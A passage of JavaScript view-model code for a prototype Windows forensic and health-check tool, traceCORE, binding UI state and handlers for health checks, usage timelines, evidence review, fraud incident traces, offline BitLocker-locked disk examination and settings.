      hcHead: HR ? HR.head : 'WORKSTATION-01 is in fair shape', hcResNote: HR ? HR.note : '', hcResNoteShow: !!(HR && HR.note),
      secFoot: 'Products come from Windows Security Center (the same list as the Windows Security app); routine service stops at shut-down and starts at start-up are left out of the history.' + (HX ? '' : ' Sample data for the mockup.'),
      hcRebuild: function () { if (self.hcRebuildLast) { self.hcRebuildLast(); return; } self.say('The report is rebuilt from collected.json into a new folder beside it.'); },
      hcCards: hcCards, healthDays: s.healthDays, setHealthDays: set('healthDays'), hcSetDates: s.healthDays === 'set', hcFrom: s.hcFrom, hcTo: s.hcTo, setHcFrom: set('hcFrom'), setHcTo: set('hcTo'),
      advOpen: s.advOpen, toggleAdv: flip('advOpen'), advToggleText: s.advOpen ? 'Hide' : 'Show',
      advSummary: extras.length ? 'Also: ' + extras.join(', ') : 'Standard checks only',
      extraToolsNote: 'Microsoft Sysinternals programs you linked in Settings > Components (Microsoft does not allow them to be shipped). Each one is checked against its fingerprint and Microsoft signature before it runs.' + (sysReady ? '' : ' Not linked on this drive, so these are off.'),
      advSys: advSys, advWin: advWin, sysMissing: !sysReady,
      optFix: s.opt.FixScript && !cmOpenX, toggleFix: function () { if (cmOpenX) { self.say('The Fix-it script is not available while a case is open: a case must never contain changes made by traceCORE. Close the case first.'); return; } var x = copy(s.opt); x.FixScript = !x.FixScript; self.setState({ opt: x }); },
      hcTicket: s.hcTicket, hcTech: s.hcTech, hcReason: s.hcReason, setHcTicket: set('hcTicket'), setHcTech: set('hcTech'), setHcReason: set('hcReason'),
      noAreas: selAreas.length === 0, startHealthStyle: primary(selAreas.length > 0),
      hcHint: selAreas.length ? 'Choose what to check and select Start check. A typical check takes 2 to 8 minutes.' : 'Choose at least one area to check.',
      startHealth: function () { if (selAreas.length) { self.startHealth(); } },
      showResults: function () { if (self.hcShowLast) { self.hcShowLast(); return; } self.setState({ health: 'results', ranNow: false }); },
      stopHealth: function () { if (self.hcStop) { self.hcStop(); return; } self.stop('health'); self.setState({ health: 'start', progress: 0, toast: 'Check stopped. Nothing was changed on this computer.' }); },
      finishNow: function () { self.stop('health'); self.setState({ progress: 100, health: 'results', ranNow: true, lastHadFix: s.opt.FixScript }); },
      newCheck: function () { self.setState({ health: 'start', progress: 0 }); },
      periodText: periodText, progress: p, barStyle: 'height: 8px; border-radius: 999px; background: #0a6cdb; width: ' + p + '%;',
      curArea: HS ? HS.area : (p >= 100 ? 'Finishing' : (selAreas[areaIdx] ? selAreas[areaIdx][1] : '')), curStep: HS ? HS.text : (selAreas[areaIdx] ? HC_STEPS[selAreas[areaIdx][0]] : ''),
      areas: areas, logLines: logLines, logCount: notes + (notes === 1 ? ' note' : ' notes') + ' · ' + problems + (problems === 1 ? ' problem' : ' problems'),
      resultsWhen: HR ? HR.when : (s.ranNow ? 'Checked today · ' + periodText.toLowerCase() : 'Checked Nov 21, 2026 · last 30 days') + ' · 1 act now, 2 fix soon, 1 plan to fix, 9 worth a look',
      secSource: HR ? HR.secSource : 'Windows Security Center · 2 antivirus, 1 anti-spyware, firewall built in',
      secProducts: (HR ? HR.products : SEC_PRODUCTS).map(function (x) { return { type: x.type, name: x.name, note: x.note, state: x.state, pill: pill(x.kind), defs: x.defs, path: x.path, sig: x.sig, sigStyle: 'font-size: 12px; ' + (x.ok ? 'color: #1c6b31;' : 'color: #a11b12;') }; }),
      secHistory: (HR ? HR.history : SEC_HISTORY).map(function (x) { return { time: x.time, kind: x.kind, pill: pill(x.k), what: x.what, src: x.src }; }),
      scores: scores, findings: findings, findTabs: findTabs, fixItems: fixItems, hasFixit: hasFixit, noFixit: !hasFixit,
      fixName: HR ? (HR.fix ? HR.fix.name : '') : (s.ranNow ? 'Fix-It_WORKSTATION-01_20261123.ps1' : 'Fix-It_WORKSTATION-01_20261121.ps1'),
      fixCount: HR ? (HR.fix ? HR.fix.items.length + ' item' + (HR.fix.items.length === 1 ? '' : 's') + '; the script asks before each one' + (HR.fix.manual ? ' · ' + HR.fix.manual + ' manual task' + (HR.fix.manual === 1 ? ' is' : 's are') + ' listed at the end of the script.' : '.') : '') : fixDefs.filter(function (x) { return s.fix[x[0]]; }).length + ' of 4 items selected · 2 manual tasks are listed at the end of the script.',
      openPdf: function () { if (self.hcOpen) { self.hcOpen('pdf'); return; } self.say(OTHER_NOTE + 'HealthCheck_WORKSTATION-01.pdf from Reports\\Health.'); },
      openFixit: function () { if (self.hcOpen) { self.hcOpen('fix'); return; } self.say(OTHER_NOTE + 'the Fix-it script in Notepad so you can read it before running it.'); },

      // usage
      uForm: s.uStage === 'form', uRunning: s.uStage === 'running', uResults: s.uStage === 'results',
      uUser: s.uUser, setUUser: set('uUser'), uUserNote: UX ? (UX.users.filter(function (u) { return u.v === s.uUser; }).map(function (u) { return u.last ? 'Last signed in to this computer about ' + u.last : ''; })[0] || (UX.users.length ? '' : 'No Windows users found on this computer.')) : (s.uUser ? 'Last signed in to this computer about ' + U_USERS[s.uUser] : ''),
      uUsers: (UX ? UX.users : Object.keys(U_USERS).map(function (k) { return { v: k }; })), uWeek: uWeek,
      uPctText: uP + '%' + (US && US.left ? ' · ' + US.left : ''), uRunUser: US ? US.user : s.uUser, uRunErr: !!(US && US.err), uRunErrText: US ? US.err : '', uCanStop: US ? US.state === 'running' : !UX, uIsProto: !UX, uEnded: !!(US && US.state !== 'running'),
      uStop: function () { if (self.usStop) { self.usStop(); } },
      uResUser: UR ? UR.user : s.uUser, uResSub: UR ? UR.sub : uPeriodText + ' · work hours ' + s.uStart + '–' + s.uEnd + ' · WORKSTATION-01',
      uWarnings: UR ? UR.warnings.map(function (w) { return { text: w }; }) : [], uLead: UR ? UR.lead : '',
      uTop: UR ? UR.top : [], uHasTop: !!(UR && UR.top.length), uSearchNote: UR ? UR.searchNote : '',
      uFrom: s.uFrom, uTo: s.uTo, setUFrom: set('uFrom'), setUTo: set('uTo'), uStart: s.uStart, uEnd: s.uEnd, setUStart: set('uStart'), setUEnd: set('uEnd'),
      uCase: s.uCase, setUCase: set('uCase'), uSites: s.uSites, setUSites: set('uSites'),
      uScheduleText: s.uSchedule || 'No schedule chosen', chooseSchedule: function () { if (self.usPickSchedule) { self.usPickSchedule(); return; } self.setState({ uSchedule: 'E:\\case\\claimed-schedule-user2.csv', uMsg: '', uMsgKind: '' }); },
      makeTemplate: function () { if (self.usTemplate) { self.usTemplate(); return; } self.setState({ uSchedule: 'E:\\case\\claimed-schedule-template.csv', uMsg: 'Template created and selected. Replace the example rows with the schedule you were given, save, then build the timeline.', uMsgKind: 'ok' }); },
      uFullUrls: s.uFullUrls, toggleUFull: flip('uFullUrls'), uShadow: s.uShadow, toggleUShadow: flip('uShadow'),
      buildUsage: function () { self.buildUsage(); }, uMsg: s.uMsg || (hrsOk.test(s.uStart.trim()) && hrsOk.test(s.uEnd.trim()) ? 'Choose the user and period, then select Build the timeline.' : ''), uMsgStyle: msgStyle(s.uMsgKind),
      uProgress: uP, uBar: 'height: 8px; border-radius: 999px; background: #0a6cdb; width: ' + uP + '%;', uStepText: US ? US.text : U_STEPS[uStepIdx], uPeriodText: US ? US.period : uPeriodText,
      uSkip: function () { self.stop('usage'); self.setState({ uProgress: 100, uStage: 'results', uTab: 'summary' }); },
      uAgain: function () { self.setState({ uStage: 'form' }); },
      openUsagePdf: function () { if (self.usOpen) { self.usOpen('pdf'); return; } self.say(OTHER_NOTE + 'Usage-Summary_' + s.uUser + '.pdf from Reports\\Usage.'); },
      uTabs: uTabs, uTabSummary: s.uTab === 'summary', uTabDays: s.uTab === 'days', uTabSites: s.uTab === 'sites',
      uStats: uStats, uPoints: uPoints, uHasSchedule: uHasSchedule, uNoSchedule: !uHasSchedule, uSched: uSched, uDays: uDays, uDay: uDay, uCats: uCats,
      uUrlNote: (UR ? UR.keepFull : s.uFullUrls) ? 'Full web addresses were kept, including the part after "?".' : 'Web addresses were shortened: the part after "?" was removed because it can contain sign-in tokens and personal data.',

      // evidence
      evTabs: evTabs, evAdd: s.evTab === 'add', evCheck: s.evTab === 'check', evKnown: s.evTab === 'known', evBuild: s.evTab === 'build',
      evCaseName: EVX ? EVX.caseName : (s.evCase || ''), setEvCase: function (e) { if (EVX) { self.evSetMeta('case', e.target.value); } else { self.setState({ evCase: e.target.value }); } },
      evExaminer: EVX ? EVX.examiner : s.examiner, setEvExam: function (e) { if (EVX) { self.evSetMeta('examiner', e.target.value); } else { self.setState({ examiner: e.target.value }); } },
      evKindOpts: EVX ? EVX.kinds.map(function (k) { return { v: k.id, n: k.name }; }) : EV_KINDS.map(function (k) { return { v: k, n: k }; }),
      evZoneOpts: (EVX ? EVX.zones : ['Not known yet', 'Eastern', 'Central', 'UTC', 'This computer']).map(function (z) { return { v: z }; }),
      evTrustOpts: (EVX ? ['Trusted', 'Ours', 'Attacker', 'Suspicious', 'Unknown'] : ['Ours', 'Theirs', 'Unknown']).map(function (z) { return { v: z }; }),
      evBusy: !!(EVX && EVX.busy && EVX.busy.state === 'running'), evBusyText: EVX && EVX.busy ? EVX.busy.text : '', evBusyPct: EVX && EVX.busy ? EVX.busy.pct : 0, evBusyBar: 'height: 8px; border-radius: 999px; background: #0a6cdb; width: ' + (EVX && EVX.busy ? EVX.busy.pct : 0) + '%;',
      evStop: function () { if (self.evStopRun) { self.evStopRun(); } }, evErr: !!(EVX && EVX.busy && EVX.busy.err), evErrText: EVX && EVX.busy ? EVX.busy.err : '',
      evCanEdit: !!(EVX && EVX.read), evAddRow: function () { if (self.evAddRowX) { self.evAddRowX(); } }, evDelRow: function () { if (self.evDelRowX) { self.evDelRowX(); } },
      evPicHas: !!(EVX && EVX.pic), evPicNone: !(EVX && EVX.pic), evPicData: EVX && EVX.pic ? EVX.pic.data : '', evPicAlt: EVX && EVX.pic ? 'Picture the record was read from: ' + EVX.pic.name : '',
      evPicBox: EVX && EVX.pic && EVX.pic.box ? 'position: absolute; border: 2px solid #ff3b30; border-radius: 3px; box-shadow: 0 0 0 9999px rgba(0, 0, 0, 0.12); left: ' + EVX.pic.box[0] + '%; top: ' + EVX.pic.box[1] + '%; width: ' + EVX.pic.box[2] + '%; height: ' + EVX.pic.box[3] + '%;' : 'display: none;',
      evPicFoot: EVX ? (EVX.pic ? 'The line this record was read from is outlined. Compare the time and values with the picture.' : 'Choose a row read from a picture or PDF to see the picture here. Rows from CSV, Excel or text files have no picture.') : 'The screenshot is shown here with the line that was read highlighted. Placeholder in this mockup.',
      evKnownAdd: function () { if (self.evKnownAddRow) { self.evKnownAddRow(); } },
      evWindow: EVX ? EVX.window : 15, setEvWindow: function (e) { if (EVX) { self.evSetMeta('window', e.target.value); } },
      evHasFolders: !!(EVX && EVX.folders.length), evFolders: EVX ? EVX.folders.map(function (f) { return { label: f.kind + ' · ' + f.name + ' · ' + f.when, on: f.on, toggle: function () { self.evToggleFolder(f.name); } }; }) : [],
      evToCase: function () { if (self.evToCaseRun) { self.evToCaseRun(); return; } self.say('Written for the incident trace: case\\bank-sessions.csv, case\\statements.csv, case\\known-locations.csv. The old files were kept as .bak.'); },
      evSummary: EVX && EVX.result ? EVX.result.summary : '',
      evFiles: evFiles,
      evAddFile: function () { if (EVX) { self.evAddFileX(); return; } var extra = EV_EXTRA_FILES[s.evExtra % EV_EXTRA_FILES.length]; self.setState({ evFiles: s.evFiles.concat([copy(extra)]), evExtra: s.evExtra + 1, evMsg: '', evRead: false }); },
      evRead: function () {
        if (EVX) { self.evReadFiles(); return; }
        if (!s.evFiles.length) { self.setState({ evMsg: 'Add at least one file.', evMsgKind: 'err' }); return; }
        self.setState({ evRead: true, evTab: 'check', evMsg: '', toast: 'Read ' + s.evFiles.length + ' files. Copies and fingerprints are in the case folder; the originals were not changed.' });
      },
      evMsg: s.evMsg, evMsgStyle: msgStyle(s.evMsgKind), evNotRead: EVX ? !EVX.read : !s.evRead,
      evRows: evRows, evOnlyCheck: s.evOnlyCheck, toggleEvOnly: flip('evOnlyCheck'), evCheckCount: EVX ? (EVX.read ? EVX.rows.filter(function (r) { return r.needs; }).length + ' of ' + EVX.rows.length + ' rows need checking' : '') : s.evRead ? evNeeds + ' of ' + EV_ROWS.length + ' rows need checking' : '',
      evPic: evPic, evSaveChecked: function () { if (EVX) { self.evSaveRows(); return; } self.say(evNeeds ? 'Saved the checked records. ' + evNeeds + ' rows still need checking.' : 'Saved the checked records.'); },
      evKnownRows: evKnownRows,
      evAddValues: function () { if (EVX) { self.evUnlistedAdd(); return; } self.say('Every phone number and IP address in the records is already listed.'); },
      evSaveKnown: function () { if (EVX) { self.evKnownSave(false); return; } self.say('Known values saved for this review.'); },
      evSaveDefault: function () { if (EVX) { self.evKnownSave(true); return; } self.say('Saved as the default list on this drive (case\\known-values.csv) and for this review.'); },
      evUseInCase: s.evUseInCase, toggleEvUse: flip('evUseInCase'), evBuilt: EVX ? !!EVX.result : s.evBuilt, evIncludedCount: EVX && EVX.result ? EVX.result.rows.length : evIncluded.length, evTimeline: evTimeline,
      evBuildMsg: s.evBuildMsg,
      evBuildNow: function () {
        if (EVX) { self.evBuildRun(); return; }
        if (!s.evRead) { self.setState({ evBuildMsg: 'Read and check the files first.', evMsgKind: 'err' }); return; }
        self.setState({ evBuilt: true, evMsgKind: 'ok', evBuildMsg: s.evUseInCase ? 'Written for the incident trace: case\\bank-sessions.csv, case\\statements.csv, case\\known-locations.csv' : 'Timeline built. Results are in Reports\\Evidence.' });
      },
      openEvPdf: function () { if (EVX) { self.evOpen('pdf'); return; } self.say(OTHER_NOTE + 'Evidence-Timeline.pdf from Reports\\Evidence.'); },

      // case timeline
      caseTabs: caseTabs, tabEvidence: s.caseTab === 'evidence', tabNumbers: s.caseTab === 'numbers', tabReview: s.caseTab === 'review', tabPublish: s.caseTab === 'publish',
      sources: sources, numbers: numbers,
      addSource: function () { self.say(OTHER_NOTE + 'a file picker, then asks what the source is, who wrote it and its time zone.'); },
      reimport: function () { self.say('Collected records brought in again. Your edits, Keep/Leave out choices and approved links were kept.'); },
      saveCaseSettings: function () { self.say('Case settings saved to case.json.'); },
      saveNumbers: function () { self.say('Known numbers and IPs saved. The draft was updated with the new labels.'); },
      filters: filters, rowList: rowList, noRows: rowList.length === 0, sel: sel,
      editText: s.editText, onEdit: set('editText'),
      keepOn: decision === 'keep', outOn: decision === 'out', keepStyle: seg(decision === 'keep'), outStyle: seg(decision === 'out'),
      setKeep: function () { self.updateRow(s.selected, { decision: 'keep' }); },
      setOut: function () { self.updateRow(s.selected, { decision: 'out' }); },
      saveRow: function () { self.updateRow(s.selected, { edit: s.editText.trim(), status: 'reviewed' }, { toast: s.selected + ' saved and marked reviewed.' }); },
      useDraft: function () { self.updateRow(s.selected, { edit: '' }, { editText: '' }); },
      noneLeft: !nextId, nextStyle: 'min-height: 44px; padding: 0 20px; border-radius: 999px; border: 0; background: transparent; font-weight: 600; ' + (nextId ? 'color: #0a6cdb;' : 'color: #6c6c70;'),
      nextReview: function () { if (nextId) { self.selectRow(nextId); } },
      pubHeading: blocked ? pendingCount + (pendingCount === 1 ? ' row still needs' : ' rows still need') + ' review' : 'Ready to publish',
      pubStats: pubStats,
      pubNote: blocked ? 'A final version can be published once every row has been reviewed. A draft can be published any time and is marked Draft on every page.' : 'Every row has been reviewed. Row numbers T01–T127 stay fixed; new rows will get letters.',
      blocked: blocked, finalStyle: primary(!blocked), nextVersion: 7 + s.versions.length - 3,
      publishFinal: function () { if (!blocked) { self.tryPublish(true); } },
      publishDraft: function () { self.tryPublish('draft'); },
      goReviewNeeded: function () { self.setState({ caseTab: 'review', filter: 'review' }); },
      pubZone: s.pubZone, setPubZone: function (e) { self.setState({ pubZone: e.target.value, zoneCheckOpen: false }); },
      heldNote: heldList.length ? heldList.join(', ') + ' has no time zone set, so its records are held out of the timeline. Set it on Case and evidence, or publish as a draft.' : '',
      zoneCheckOpen: s.zoneCheckOpen && zp.length > 0,
      zoneCheckTitle: zp.length + (zp.length === 1 ? ' row you edited has' : ' rows you edited have') + ' times converted to ' + s.pubZone + '. Check before publishing:',
      zoneCheckRows: zp.map(function (r) { return { t: r.id + ' · ' + convertClock(r.time, zOff, refHour(r)), before: s.rows[r.id].edit, after: convertClock(s.rows[r.id].edit, zOff, refHour(r)) }; }),
      confirmZone: function () { var zc = copy(s.zoneChecked); zp.forEach(function (r) { zc[r.id + '|' + s.pubZone + '|' + s.rows[r.id].edit] = true; }); self.setState({ zoneChecked: zc, zoneCheckOpen: false }, function () { self.publish(s.zoneCheckFinal === true); }); },
      cancelZone: function () { self.setState({ zoneCheckOpen: false, caseTab: 'review' }); },
      ctChoose: false, ctOpenCase: true, ctShowBack: false, ctBack: function () {}, ctTitle: 'Example Bank ACH Matter', ctSub: s.org + ' · user1 · WORKSTATION-01 · main period 11/02 – 11/05/2026 · Eastern',
      ctList: [], ctListEmpty: false, ctNewOpen: false, ctMsg: '', ctMsgReview: '', ctMsgStyle: msgStyle(''), ctAddOpen: false, ctRunsOpen: false, ctRuns: [], ctRunsEmpty: false, ctShowSettings: false, cs: {},
      noSources: false, caseZoneWord: 'Eastern', caseZoneVal: 'Eastern', numAddShow: false, ctShowDraftBtn: false, rowsHead: 'Monday 11/02, morning', pubSample: true, noVersions: false, pubZoneWord: s.pubZone,
      pvTitle: 'Example Bank ACH Matter: Timeline of Events, 11/02–11/05/2026', pvSub: s.org + ' · User accounts user1 · Computer WORKSTATION-01', pvSources: 'B01 bank email · B02 bank screenshots · B03 ACH notices · C01 AT&T · S01 statements · laptop records', pvDay: 'Monday 11/02, morning', pvFoot: 'Example Bank ACH Matter', pvPages: 'Page 1 of 14',
      versionList: versionList, previewRows: previewRows, previewStatus: blocked ? 'Draft, 11/23/2026' : 'Final, 11/23/2026', previewFooter: blocked ? 'Draft' : 'Final',

      // fraud
      fSteps: fSteps, f0: s.fStep === 0, f1: s.fStep === 1, f2: s.fStep === 2, f3: s.fStep === 3, f4: s.fStep === 4,
      fCase: s.fCase, setFCase: set('fCase'), fNotes: s.fNotes, setFNotes: set('fNotes'),
      fUsers: Object.keys(s.fUsers).map(function (u) { return { name: u, on: s.fUsers[u], toggle: function () { var x = copy(s.fUsers); x[u] = !x[u]; self.setState({ fUsers: x }); } }; }),
      fBank: s.fBank, setFBank: set('fBank'), fStm: s.fStm, setFStm: set('fStm'),
      fBrowse: function () { self.say(OTHER_NOTE + 'a file picker for CSV files.'); },
      fBrowseStm: function () { self.say(OTHER_NOTE + 'a file picker for CSV files.'); },
      fEditStm: function () { self.say(OTHER_NOTE + 'statements.csv in Excel or Notepad (it is created from a template if missing).'); },
      fFrom: s.fFrom, fTo: s.fTo, fFromT: s.fFromT, fToT: s.fToT, setFFrom: set('fFrom'), setFTo: set('fTo'), setFFromT: set('fFromT'), setFToT: set('fToT'),
      fWhole: s.fWhole, toggleFWhole: flip('fWhole'),
      fRangeText: rangeOk ? (Math.round((Date.parse(s.fTo) - Date.parse(s.fFrom)) / 86400000) + 1) + ' days: ' + fmtDate(s.fFrom) + ' ' + (s.fWhole ? '00:00' : s.fFromT) + ' through ' + fmtDate(s.fTo) + ' ' + (s.fWhole ? '23:59' : s.fToT) : 'INVALID - go back to step 2', fRangeStyle: msgStyle(rangeOk ? '' : 'err'),
      fTimes: s.fTimes, setFTimes: set('fTimes'), fTerms: s.fTerms, setFTerms: set('fTerms'), fMailCopy: s.fMailCopy, toggleFMail: flip('fMailCopy'),
      fChecks: fChecks, fScanFolder: s.fScanFolder, setFScan: set('fScanFolder'), fLimit: s.fLimit, setFLimit: set('fLimit'), fKeepPage: s.fKeepPage, toggleFKeepPage: flip('fKeepPage'),
      fTestKit: function () { self.say('Toolkit startup check passed: MFTECmd, SrumECmd, SQLECmd, Hindsight, SQLite Dissect and CCL all started. traceCORE\'s NTFS reader loaded.'); },
      fSaveTo: s.fSaveTo, setFSaveTo: set('fSaveTo'), fSummary: fSummary,
      fPreText: fPreText, fPreStyle: 'font-size: 14px; font-weight: 600; ' + (s.fPre === 'done' ? 'color: #1c6b31;' : 'color: #3c3c43;'), fPreRows: fPreRows,
      fRunPreflight: function () { self.fRunPreflight(); }, fOpenPdf: s.fOpenPdf, toggleFOpenPdf: flip('fOpenPdf'),
      fDone: fDone || !!s.fStopped, fRunningNow: s.fStep === 4 && !fDone && !s.fStopped,
      fCanStop: s.fStep === 4 && !fDone && !s.fStopped, fStopAsk: !!s.fStopAsk && !fDone && !s.fStopped,
      fAskStop: function () { self.setState({ fStopAsk: true }); }, fStopCancel: function () { self.setState({ fStopAsk: false }); },
      fStopNow: function () { self.stop('fraud'); self.setState({ fStopAsk: false, fStopped: true }); self.say('Incident trace stopped. What was collected stays in the case folder; no master PDF was made.'); },
      fMasterLabel: s.fStopped ? 'Show what was collected' : 'Open the master PDF',
      fSkip: function () { self.stop('fraud'); self.setState({ fPct: 100 }); },
      fOpenMaster: function () { self.say(OTHER_NOTE + 'the master PDF from ' + s.fSaveTo + '\\' + s.fCase + '.'); },
      fNewCase: function () { self.setState({ fStep: 0, fMax: 0, fPct: 0, fPre: '' }); },
      fShowNav: s.fStep < 4, __run: fRun, fAtStart: s.fStep === 0, fBackStyle: secondary(s.fStep > 0),
      fBack: function () { if (s.fStep > 0) { self.setState({ fStep: s.fStep - 1, fMsg: '' }); } },
      fNextLabel: s.fStep === 3 ? 'Run incident trace' : 'Next',
      fNext: function () {
        var err = self.fValidate(s.fStep);
        if (err) { self.setState({ fMsg: err, fMsgKind: 'err' }); return; }
        if (s.fStep === 3) { self.fStartRun(); return; }
        self.setState({ fStep: s.fStep + 1, fMax: Math.max(s.fMax, s.fStep + 1), fMsg: '' });
      },
      fMsg: s.fMsg, fMsgStyle: msgStyle(s.fMsgKind),

      // offline
      oIntro: (OX ? OX.pe : s.oFrom === 'pe') ? 'Started from the tool USB (Windows PE). The computer\'s own Windows is not running.' : 'Examine a Windows disk from another computer that is connected to this one (USB dock or second drive).',
      oFromWin: s.oFrom === 'win', oFromPe: s.oFrom === 'pe', oWinStyle: seg(s.oFrom === 'win'), oPeStyle: seg(s.oFrom === 'pe'),
      oSetWin: function () { self.setState({ oFrom: 'win' }); }, oSetPe: function () { self.setState({ oFrom: 'pe' }); },
      oSetup: s.oStage === 'setup', oRunning: s.oStage === 'running', oDone: s.oStage === 'done', oShowFrom: !OX,
      oDrives: oDrives, oCantUnlock: oCantUnlock, oUnlockBtnStyle: secondary(!oCantUnlock) + ' align-self: flex-start;',
      oOpenUnlock: function () { if (!oCantUnlock) { self.setState({ oUnlockOpen: true, oUnlockErr: '', oSecret: '' }); } },
      oUnlockOpen: s.oUnlockOpen, oSelLetter: oDrive ? oDrive.letter : '',
      oByKey: s.oByKey, oByPw: !s.oByKey, oKeyStyle: seg(s.oByKey), oPwStyle: seg(!s.oByKey),
      oUseKey: function () { self.setState({ oByKey: true, oSecret: '', oUnlockErr: '' }); }, oUsePw: function () { self.setState({ oByKey: false, oSecret: '', oUnlockErr: '' }); },
      oSecretLabel: s.oByKey ? 'Recovery key (48 digits)' : 'BitLocker password', oInputType: s.oShow ? 'text' : 'password',
      oSecret: s.oSecret, oSetSecret: set('oSecret'), oShow: s.oShow, oToggleShow: flip('oShow'), oUnlockErr: s.oUnlockErr,
      oUnlock: function () { self.oUnlock(); }, oCloseUnlock: function () { self.setState({ oUnlockOpen: false, oSecret: '', oUnlockErr: '' }); },
      oFillSample: function () { self.setState({ oByKey: true, oSecret: '111111-222222-333333-444444-555555-666666-777777-888888', oUnlockErr: '' }); },
      oEvid: s.oEvid, oNoEvid: !s.oEvid, oToggleEvid: flip('oEvid'), oBrowser: s.oBrowser && s.oEvid, oToggleBrowser: flip('oBrowser'), oWu: s.oWu && s.oEvid, oToggleWu: flip('oWu'),
      oDel: s.oDel, oToggleDel: flip('oDel'),
      oHealth: s.oHealth, oNoHealth: !s.oHealth, oToggleHealth: flip('oHealth'), oDays: s.oDays, oSetDays: set('oDays'),
      oCase: s.oCase, oSetCase: set('oCase'),
      oMsg: s.oMsg || 'Select the drive that has Windows on it (unlock it first if it says LOCKED), then Start. Results are saved on the tool USB in Reports.', oMsgStyle: msgStyle(s.oMsgKind),
      oStart: function () { self.oStart(); },
      oProgress: OX && OX.status ? OX.status.pct : s.oProgress, oBar: 'height: 8px; border-radius: 999px; background: #0a6cdb; width: ' + (OX && OX.status ? OX.status.pct : s.oProgress) + '%;', oStepText: OX ? (OX.status ? OX.status.text : 'Starting') : (oSteps[oStepIdx] || ''),
      oLeft: OX && OX.status ? OX.status.left : '', oSkipLabel: OX ? 'Stop' : 'Skip ahead (prototype)',
      oSkip: function () { if (OX) { self.offStop(); return; } self.stop('offline'); self.setState({ oProgress: 100, oStage: 'done' }); },
      oDoneTitle: OX && OX.result && OX.result.state !== 'done' ? 'Stopped' : 'Finished', oDoneErr: OX && OX.result ? OX.result.error : '',
      oFind: (OX && OX.result ? OX.result.findings : []).map(function (f) { return { p: f.p, title: f.title, pill: pill(f.p === 'Act now' ? 'red' : 'orange') }; }), oHasFind: !!(OX && OX.result && OX.result.findings.length),
      oNoReport: !!(OX && OX.result && !OX.result.html && !OX.pe), oCanFolder: !!(OX && OX.result && !OX.pe), oOpenFolder: function () { if (OX) { self.offOpen('folder'); } },
      oResults: oResults.map(function (x) { return { k: x[0], v: x[1] }; }),
      oDoneNote: OX ? (OX.pe ? 'Open the HTML and PDF report on any computer after restarting.' : (OX.result && OX.result.state !== 'done' ? 'The drive was only read. What was copied before it stopped stays in the folder.' : 'The drive was read without changing it.')) : s.oFrom === 'pe' ? 'Open the HTML and PDF report on any computer after restarting.' : 'The drive was read without changing it.',
      oOpenLabel: (OX ? OX.pe : s.oFrom === 'pe') ? 'Restart the computer' : 'Open the report',
      oOpenReport: function () { if (OX) { self.offOpen('report'); return; } self.say(s.oFrom === 'pe' ? 'In the real tool this restarts the computer; remove the USB to start its own Windows.' : OTHER_NOTE + 'the HTML report.'); },
      oAgain: function () { if (OX) { self.offAgain(); return; } self.setState({ oStage: 'setup', oProgress: 0 }); },

      // checks / reports
      guide: guide, openGuide: function () { self.say(OTHER_NOTE + 'WHAT-IT-CHECKS.html in the browser.'); },
      repFilters: repFilters, reports: reports,

      // diagnostics
      diagFilters: diagFilters, diagItems: diagItems, noDiag: diagItems.length === 0, env: env,
      diagRuns: DX ? DX.runs : 23, diagDays: DX ? DX.days : s.logDays,
      saveDiag: function () { if (self.saveDiagnostics) { self.saveDiagnostics(); return; } self.say('Saved Diagnostics_WORKSTATION-01_20261123-2148.zip to Reports\\_logs. It holds logs only, never evidence or reports.'); },

      // settings
      setTabs: setTabs, stComponents: s.setTab === 'components', stGeneral: s.setTab === 'general', stLicences: s.setTab === 'licences', stOnline: s.setTab === 'online', stItp: s.setTab === 'itp',
      compGroups: compGroups, comp: comp, compHasPage: !!cSel.page,
      sysSelected: cSel.group === 'get', otherSelected: cSel.group !== 'get',
      sysNeedsLink: !(internal || s.linked[cSel.id]), sysLinked: (cSel.group === 'get') && (internal || !!s.linked[cSel.id]), canUnlink: !internal,
      sysFiles: (cSel.id === 'sysinternals' ? SYS_FILES : (cSel.files || [])).map(function (n) { return { name: n, check: cSel.check || '' }; }),
      accepted: s.accepted, toggleAccept: flip('accepted'),
      downloadDisabled: !dlEnabled, downloadStyle: primary(dlEnabled),
      downloadLabel: s.allowDl ? 'Download for me' : 'Downloads are turned off in General',
      download: function () { if (dlEnabled) { self.startDownload(); } },
      downloading: downloading, dlProgress: Math.max(0, s.dl), dlBar: 'height: 6px; border-radius: 999px; background: #0a6cdb; width: ' + Math.max(0, s.dl) + '%;',
      dlText: 'Downloading from ' + (cSel.host || 'the maker') + (cSel.id === 'sysinternals' ? ' · ' + Math.min(8, Math.floor(Math.max(0, s.dl) / 12.5) + 1) + ' of 8' : '') + ' · ' + (cSel.id === 'libpff' || cSel.id === 'bulk_extractor' ? 'checking the fingerprint' : 'checking the signature'),
      linkFiles: function () { self.setLinked(cSel.id, true, { toast: cSel.name + ' linked from the files you chose. ' + (cSel.check || '') + '.' }); },
      linkFolder: function () { self.setLinked(cSel.id, true, { toast: cSel.name + ' linked from the folder. ' + (cSel.check || '') + '.' }); },
      unlink: function () { self.setLinked(cSel.id, false, { accepted: false, toast: cSel.name + ' unlinked.' + (cSel.id === 'sysinternals' ? ' The checks that use them will be skipped and the report will say so.' : (cSel.id === 'libpff' ? ' Classic Outlook PST/OST files will be listed as not read.' : cSel.id === 'bulk_extractor' ? ' The page-file search will be skipped and the report will say so.' : ' traceCORE\'s own NTFS reader is still used.')) }); },
      openLicence: function () { self.say(OTHER_NOTE + 'the licence file for ' + cSel.name + '.'); },
      openMaker: function () { self.say(OTHER_NOTE + (cSel.page || 'the maker\'s page') + ' in the browser.'); },
      org: s.org, setOrg: set('org'), examiner: s.examiner, setExaminer: set('examiner'), tz: s.tz, setTz: set('tz'),
      healthDaysSetting: s.healthDaysSetting, setHealthDaysSetting: set('healthDaysSetting'),
      logDays: s.logDays, setLogDays: set('logDays'), openWhenDone: s.openWhenDone, toggleOpen: flip('openWhenDone'), allowDl: s.allowDl, toggleAllowDl: flip('allowDl'),
      saveSettings: function () {
        var d = String(s.healthDaysSetting);
        self.setState({ healthDays: (d === '7' || d === '30' || d === '90') ? d : s.healthDays, toast: 'Settings saved to settings.json on this drive. New cases use ' + s.org + ' and ' + s.tz + ' time.' });
      },
      tz: s.tz, notices: notices
    }, fRun, rpVals);
  }
}
